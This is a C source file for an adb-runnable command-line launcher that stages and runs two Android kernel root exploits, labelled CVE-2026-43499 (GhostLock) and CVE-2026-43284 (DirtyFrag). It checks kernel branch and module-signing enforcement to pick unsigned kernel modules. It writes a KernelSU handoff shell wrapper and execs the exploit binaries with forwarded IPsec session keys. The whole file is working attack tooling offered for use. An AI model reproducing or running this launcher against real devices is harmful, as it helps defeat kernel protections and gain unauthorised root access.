/* temproot-cli: adb-runnable front end for the Temporary Root exploit binaries.
 *
 * Push the CLI next to the binaries it drives and run it from an adb shell:
 *   adb push temproot-cli libghostlock.so /data/local/tmp/
 *   adb shell chmod +x /data/local/tmp/temproot-cli
 *   adb shell /data/local/tmp/temproot-cli check
 *
 * GhostLock runs standalone: it only needs a compiled <uname -r>.glk1 profile
 * and the GhostLock core. DirtyFrag needs the ESP session (SA + encapsulation
 * socket) that only the app's IpSecManager can create, so its subcommand just
 * forwards the session arguments the caller supplies to libtemproot.so.
 */

#include <ctype.h>
#include <errno.h>
#include <limits.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/utsname.h>
#include <unistd.h>
#include <zlib.h>

#ifdef __ANDROID__
#include <sys/system_properties.h>
#else
#define PROP_VALUE_MAX 92
#endif

#define PROFILE_DIR_DEFAULT "/data/local/tmp"
#define DIR_SEP             '/'

static const char kUsage[] =
        "usage: temproot-cli <command> [options]\n"
        "\n"
        "commands:\n"
        "  check [--profile-dir DIR] [--bin PATH] [--core PATH] [--ksud PATH]\n"
        "        report kernel, module and profile readiness for both paths\n"
        "  ghostlock <profile.glk1> [--core PATH] [--ksud PATH] [--bootstrap PATH]\n"
        "            [--home DIR] [-- ARGS...]\n"
        "        run the GhostLock core (CVE-2026-43499) on a compiled profile\n"
        "  dirtyfrag [--bin PATH] [-- ARGS...]\n"
        "        exec libtemproot.so (CVE-2026-43284) with the forwarded ESP session\n"
        "        arguments (--encap-port --sender-port --spi --aes-key --lkm ...)\n";

/* Keep in sync with DirtyFragStrategy.SUPPORTED_LKMS and CMakeLists.txt. */
static const char *const kSupportedLkms[][2] = {
        {"12", "5.10"},
        {"13", "5.10"}, {"13", "5.15"},
        {"14", "5.15"}, {"14", "6.1"},
        {"15", "6.6"},
        {"16", "6.12"},
        {"17", "6.18"},
};

/* ---- small helpers ---- */

static void hint(const char *fmt, ...) {
    va_list ap;
    fputs("  ! ", stdout);
    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    putchar('\n');
}

static void line(const char *fmt, ...) {
    va_list ap;
    fputs("  * ", stdout);
    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    putchar('\n');
}

static int file_exists(const char *path) {
    struct stat st;
    return path && stat(path, &st) == 0 && S_ISREG(st.st_mode);
}

/* Directory containing this binary; the default home for its siblings. */
static int self_dir(char *out, size_t n) {
    ssize_t len = readlink("/proc/self/exe", out, n - 1);
    if (len <= 0) return -1;
    out[len] = '\0';
    char *sep = strrchr(out, DIR_SEP);
    if (!sep) return -1;
    *sep = '\0';
    return 0;
}

static void first_existing(char *out, size_t n, const char *const *names, size_t count,
                           const char *dir) {
    out[0] = '\0';
    if (!dir || !dir[0]) return;
    for (size_t i = 0; i < count; i++) {
        char cand[PATH_MAX];
        snprintf(cand, sizeof(cand), "%s/%s", dir, names[i]);
        if (file_exists(cand)) {
            snprintf(out, n, "%s", cand);
            return;
        }
    }
}

/* ---- device properties ---- */

#ifdef __ANDROID__

static int read_prop(const char *name, char *out, size_t n) {
    __system_property_get(name, out);
    return out[0] ? 0 : -1;
}

#else

/* Host build (sandbox smoke test): no properties, report unknown. */
static int read_prop(const char *name, char *out, size_t n) {
    (void)name;
    if (n) out[0] = '\0';
    return -1;
}

#endif

static int equals_ignore_case(const char *a, const char *b) {
    while (*a && *b) {
        if (tolower((unsigned char)*a) != tolower((unsigned char)*b)) return 0;
        a++;
        b++;
    }
    return *a == *b;
}

static int samsung_device(void) {
    char v[PROP_VALUE_MAX];
    if (read_prop("ro.product.manufacturer", v, sizeof(v)) == 0 && equals_ignore_case(v, "samsung"))
        return 1;
    if (read_prop("ro.product.brand", v, sizeof(v)) == 0 && equals_ignore_case(v, "samsung"))
        return 1;
    return 0;
}

/* Android release from ro.build.version.release, falling back to the SDK
 * mapping DirtyFragStrategy uses when the release string is not a number. */
static int android_release(void) {
    char v[PROP_VALUE_MAX];
    if (read_prop("ro.build.version.release", v, sizeof(v)) == 0) {
        char *end;
        long release = strtol(v, &end, 10);
        if (end != v && release >= 12 && release <= 99) return (int)release;
    }
    int sdk = 0;
    if (read_prop("ro.build.version.sdk", v, sizeof(v)) == 0) sdk = atoi(v);
    if (sdk >= 35) return 15;
    if (sdk == 34) return 14;
    if (sdk == 33) return 13;
    return 12;
}

/* ---- kernel gates ---- */

static void kernel_branch(const char *release, int *major, int *minor) {
    *major = 0;
    *minor = 0;
    sscanf(release, "%d.%d", major, minor);
}

/* Reads one key from /proc/config.gz; 0 found, 1 absent, -1 unreadable. */
static int kernel_config(const char *key, char *out, size_t n) {
    gzFile f = gzopen("/proc/config.gz", "rb");
    if (!f) return -1;
    size_t klen = strlen(key);
    char buf[512];
    int rc = 1;
    while (gzgets(f, buf, sizeof(buf))) {
        if (strncmp(buf, key, klen) == 0 && buf[klen] == '=') {
            char *val = buf + klen + 1;
            char *nl = strpbrk(val, "\r\n");
            if (nl) *nl = '\0';
            while (*val == ' ' || *val == '\t') val++;
            snprintf(out, n, "%s", val);
            rc = 0;
            break;
        }
    }
    gzclose(f);
    return rc;
}

/* Same matching rule as DirtyFragStrategy.moduleFor: exact android release
 * first, then the first module built for the kernel branch. */
static const char *module_for(int android, int major, int minor) {
    char branch[16];
    snprintf(branch, sizeof(branch), "%d.%d", major, minor);
    const char *fallback = NULL;
    for (size_t i = 0; i < sizeof(kSupportedLkms) / sizeof(kSupportedLkms[0]); i++) {
        if (strcmp(kSupportedLkms[i][1], branch) != 0) continue;
        static char name[64];
        snprintf(name, sizeof(name), "temproot-android%s-%s.ko",
                 kSupportedLkms[i][0], kSupportedLkms[i][1]);
        if (atoi(kSupportedLkms[i][0]) == android) return name;
        if (!fallback) fallback = name;
    }
    return fallback;
}

/* "temproot" | "dfr" | "none" — mirrors DirtyFragStrategy.lkmMode. */
static const char *lkm_mode(const char *module, int sig_force, int samsung) {
    if (!module || sig_force) return "none";
    return samsung ? "dfr" : "temproot";
}

/* ---- check ---- */

static int cmd_check(int argc, char **argv) {
    const char *profile_dir = NULL;
    const char *bin_override = NULL;
    const char *core_override = NULL;
    const char *ksud_override = NULL;
    for (int i = 0; i < argc; i++) {
        if (!strcmp(argv[i], "--profile-dir") && i + 1 < argc) profile_dir = argv[++i];
        else if (!strcmp(argv[i], "--bin") && i + 1 < argc) bin_override = argv[++i];
        else if (!strcmp(argv[i], "--core") && i + 1 < argc) core_override = argv[++i];
        else if (!strcmp(argv[i], "--ksud") && i + 1 < argc) ksud_override = argv[++i];
        else { fputs(kUsage, stdout); return 2; }
    }

    struct utsname uts;
    if (uname(&uts) != 0) {
        printf("check: uname failed: %s\n", strerror(errno));
        return 2;
    }

    char home[PATH_MAX];
    if (self_dir(home, sizeof(home)) != 0) snprintf(home, sizeof(home), ".");

    int major, minor;
    kernel_branch(uts.release, &major, &minor);
    char branch[16];
    snprintf(branch, sizeof(branch), "%d.%d", major, minor);

    char manufacturer[PROP_VALUE_MAX] = "unknown";
    read_prop("ro.product.manufacturer", manufacturer, sizeof(manufacturer));

    printf("* arch: %s\n", uts.machine);
    printf("* kernel: %s\n", uts.release);
    printf("* android release: %d\n", android_release());
    printf("* manufacturer: %s\n\n", manufacturer);

    if (strcmp(uts.machine, "aarch64") != 0)
        hint("this build targets arm64-v8a; %s is not supported", uts.machine);

    /* DirtyFrag */
    char sig[512] = "";
    int sig_rc = kernel_config("CONFIG_MODULE_SIG_FORCE", sig, sizeof(sig));
    int sig_force = sig_rc == 0 && !strcmp(sig, "y");
    const char *module = module_for(android_release(), major, minor);
    const char *lkm = lkm_mode(module, sig_force, samsung_device());

    printf("DirtyFrag (CVE-2026-43284)\n");
    if (major < 5)
        hint("non-GKI %s vendor kernel: no module is built for it", branch);
    else if (!module)
        hint("no module exists for branch %s", branch);
    else
        line("kernel branch %s -> module %s", branch, module);
    if (sig_rc < 0)
        line("CONFIG_MODULE_SIG_FORCE: /proc/config.gz unreadable, assuming it does not block");
    else if (sig_force)
        hint("CONFIG_MODULE_SIG_FORCE=y: the unsigned bundled modules cannot load");
    else
        line("CONFIG_MODULE_SIG_FORCE: not enforced");
    line("mode: %s%s", lkm,
         !strcmp(lkm, "dfr") ? " (GhostSam chain tail; samsung device)" : "");

    char bin[PATH_MAX], core[PATH_MAX], ksud[PATH_MAX], bootstrap[PATH_MAX];
    if (bin_override) snprintf(bin, sizeof(bin), "%s", bin_override);
    else {
        static const char *const dirtyfrag_names[] = {"libtemproot.so", "temproot"};
        first_existing(bin, sizeof(bin), dirtyfrag_names, 2, home);
    }
    if (core_override) snprintf(core, sizeof(core), "%s", core_override);
    else {
        static const char *const ghostlock_names[] = {"libghostlock.so", "ghostlock"};
        first_existing(core, sizeof(core), ghostlock_names, 2, home);
    }
    if (ksud_override) snprintf(ksud, sizeof(ksud), "%s", ksud_override);
    else {
        static const char *const ksud_names[] = {"ksud", "libksud.so"};
        first_existing(ksud, sizeof(ksud), ksud_names, 2, home);
    }
    static const char *const bootstrap_names[] = {"bootstrap", "libbootstrap.so"};
    first_existing(bootstrap, sizeof(bootstrap), bootstrap_names, 2, home);

    line("%s: %s", bin_override ? "libtemproot.so (--bin)" : "libtemproot.so",
         bin[0] ? bin : "not staged next to temproot-cli");
    line("ksud: %s", ksud[0] ? ksud : "not staged (push it from the manager apk)");
    if (bin[0] && ksud[0]) {
        hint("the ESP session can only be opened by the app (IpSecManager); run\n"
             "    `temproot-cli dirtyfrag` with the session arguments from the app's console,\n"
             "    or run the exploit from the app itself");
    }

    /* GhostLock */
    printf("\nGhostLock (CVE-2026-43499)\n");
    if (!profile_dir) profile_dir = getenv("GHOSTLOCK_HOME");
    if (!profile_dir || !profile_dir[0]) profile_dir = getenv("TMPDIR");
    if (!profile_dir || !profile_dir[0]) profile_dir = PROFILE_DIR_DEFAULT;
    line("profile dir: %s (override with --profile-dir or GHOSTLOCK_HOME)", profile_dir);

    char glk1[PATH_MAX], conf[PATH_MAX];
    snprintf(glk1, sizeof(glk1), "%s/%s.glk1", profile_dir, uts.release);
    snprintf(conf, sizeof(conf), "%s/%s.conf", profile_dir, uts.release);
    line("%s: %s", glk1, file_exists(glk1) ? "found"
          : (file_exists(conf) ? "missing - compile the .conf on the host (profile-compiler)"
                               : "missing"));
    line("%s: %s", conf, file_exists(conf) ? "found" : "missing");
    line("%s: %s", core_override ? "core (--core)" : "libghostlock.so",
         core[0] ? core : "not staged next to temproot-cli");
    if (!ksud[0] && !file_exists(ksud)) line("ksud: not staged (root lands, KernelSU handoff needs it)");

    int dirtyfrag_ready = bin[0] && strcmp(lkm, "none") != 0 && ksud[0];
    int ghostlock_ready = core[0] && file_exists(glk1);
    printf("\nverdict: dirtyfrag %s, ghostlock %s\n",
           dirtyfrag_ready ? "ready" : "not ready",
           ghostlock_ready ? "ready" : "not ready");
    return dirtyfrag_ready || ghostlock_ready ? 0 : 1;
}

/* ---- ghostlock ---- */

/* Same handoff wrapper GhostLockStrategy stages: protections first, the real
 * ksud, then the soft reboot once late-load succeeded. Falls back to the real
 * ksud directly when no bootstrap binary is staged. */
static int write_ksud_wrapper(const char *path, const char *bootstrap, const char *ksud) {
    FILE *f = fopen(path, "w");
    if (!f) {
        printf("ghostlock: cannot write %s: %s\n", path, strerror(errno));
        return -1;
    }
    fprintf(f,
            "#!/system/bin/sh\n"
            "\"%s\" --protect \"%s\"\n"
            "\"%s\" \"$@\"\n"
            "rc=$?\n"
            "[ $rc -eq 0 ] && \"%s\" --reboot \"%s\"\n"
            "exit $rc\n",
            bootstrap, ksud, ksud, bootstrap, ksud);
    fclose(f);
    if (chmod(path, 0755) != 0) {
        printf("ghostlock: chmod %s failed: %s\n", path, strerror(errno));
        return -1;
    }
    return 0;
}

static int cmd_ghostlock(int argc, char **argv) {
    if (argc < 1 || !strncmp(argv[0], "--", 2)) {
        fputs(kUsage, stdout);
        return 2;
    }
    const char *profile = argv[0];
    const char *core_override = NULL;
    const char *ksud_override = NULL;
    const char *bootstrap_override = NULL;
    const char *home_override = NULL;
    int extra = argc;
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--core") && i + 1 < argc) core_override = argv[++i];
        else if (!strcmp(argv[i], "--ksud") && i + 1 < argc) ksud_override = argv[++i];
        else if (!strcmp(argv[i], "--bootstrap") && i + 1 < argc) bootstrap_override = argv[++i];
        else if (!strcmp(argv[i], "--home") && i + 1 < argc) home_override = argv[++i];
        else if (!strcmp(argv[i], "--")) { extra = i + 1; break; }
        else { fputs(kUsage, stdout); return 2; }
    }

    if (!file_exists(profile)) {
        printf("ghostlock: %s not found\n", profile);
        return 2;
    }
    char home[PATH_MAX];
    if (self_dir(home, sizeof(home)) != 0) snprintf(home, sizeof(home), ".");

    char core[PATH_MAX];
    if (core_override) snprintf(core, sizeof(core), "%s", core_override);
    else {
        static const char *const names[] = {"libghostlock.so", "ghostlock"};
        first_existing(core, sizeof(core), names, 2, home);
    }
    if (!core[0]) {
        printf("ghostlock: libghostlock.so not found next to temproot-cli (use --core)\n");
        return 2;
    }

    const char *env_home = getenv("GHOSTLOCK_HOME");
    const char *base = home_override ? home_override
                       : (env_home && env_home[0] ? env_home : PROFILE_DIR_DEFAULT);

    char ksud[PATH_MAX], bootstrap[PATH_MAX];
    if (ksud_override) snprintf(ksud, sizeof(ksud), "%s", ksud_override);
    else {
        static const char *const ksud_names[] = {"ksud", "libksud.so"};
        first_existing(ksud, sizeof(ksud), ksud_names, 2, home);
    }
    if (bootstrap_override) snprintf(bootstrap, sizeof(bootstrap), "%s", bootstrap_override);
    else {
        static const char *const bootstrap_names[] = {"bootstrap", "libbootstrap.so"};
        first_existing(bootstrap, sizeof(bootstrap), bootstrap_names, 2, home);
    }

    char wrapper[PATH_MAX];
    wrapper[0] = '\0';
    if (ksud[0] && bootstrap[0]) {
        snprintf(wrapper, sizeof(wrapper), "%s/ksud.sh", base);
        if (write_ksud_wrapper(wrapper, bootstrap, ksud) != 0) wrapper[0] = '\0';
    }

    int nextra = extra < argc ? argc - extra : 0;
    char **child = calloc((size_t)(3 + nextra) + 1, sizeof(char *));
    if (!child) return 2;
    int k = 0;
    child[k++] = core;
    child[k++] = "--load-prebuilt-profile";
    child[k++] = (char *)profile;
    for (int i = extra; i < argc; i++) child[k++] = argv[i];

    setenv("GHOSTLOCK_HOME", base, 1);
    setenv("TMPDIR", base, 1);
    if (wrapper[0]) {
        printf("ghostlock: handoff wrapper %s (bootstrap %s, ksud %s)\n", wrapper, bootstrap, ksud);
        setenv("GHOSTLOCK_KSUD", wrapper, 1);
    } else if (ksud[0]) {
        printf("ghostlock: no bootstrap staged, handing off to ksud directly\n");
        setenv("GHOSTLOCK_KSUD", ksud, 1);
    } else {
        printf("ghostlock: no ksud staged; the core falls back to its builtin manager list\n");
    }

    execv(core, child);
    printf("ghostlock: exec %s failed: %s\n", core, strerror(errno));
    return 2;
}

/* ---- dirtyfrag ---- */

static int cmd_dirtyfrag(int argc, char **argv) {
    const char *bin_override = NULL;
    int extra = argc;
    for (int i = 0; i < argc; i++) {
        if (!strcmp(argv[i], "--bin") && i + 1 < argc) bin_override = argv[++i];
        else if (!strcmp(argv[i], "--")) { extra = i + 1; break; }
        else { fputs(kUsage, stdout); return 2; }
    }

    char bin[PATH_MAX];
    if (bin_override) snprintf(bin, sizeof(bin), "%s", bin_override);
    else {
        char home[PATH_MAX];
        if (self_dir(home, sizeof(home)) != 0) snprintf(home, sizeof(home), ".");
        static const char *const names[] = {"libtemproot.so", "temproot"};
        first_existing(bin, sizeof(bin), names, 2, home);
    }
    if (!bin[0]) {
        printf("dirtyfrag: libtemproot.so not found next to temproot-cli (use --bin)\n");
        return 2;
    }
    if (extra >= argc) {
        hint("libtemproot.so needs the ESP session arguments; from the app's console or\n"
             "    your own session: --encap-port N --sender-port N --spi N --aes-key HEX\n"
             "    --lkm temproot|dfr [--soft-reboot 0|1] [--ksud-src PATH]");
        return 2;
    }

    int nargs = 1 + (argc - extra);
    char **child = calloc((size_t)nargs + 1, sizeof(char *));
    if (!child) return 2;
    child[0] = bin;
    for (int i = extra; i < argc; i++) child[i - extra + 1] = argv[i];

    execv(bin, child);
    printf("dirtyfrag: exec %s failed: %s\n", bin, strerror(errno));
    return 2;
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc < 2 || !strcmp(argv[1], "help") || !strcmp(argv[1], "--help")) {
        fputs(kUsage, stdout);
        return argc < 2 ? 2 : 0;
    }
    const char *cmd = argv[1];
    if (!strcmp(cmd, "check")) return cmd_check(argc - 2, argv + 2);
    if (!strcmp(cmd, "ghostlock")) return cmd_ghostlock(argc - 2, argv + 2);
    if (!strcmp(cmd, "dirtyfrag")) return cmd_dirtyfrag(argc - 2, argv + 2);
    fprintf(stderr, "temproot-cli: unknown command '%s'\n\n%s", cmd, kUsage);
    return 2;
}
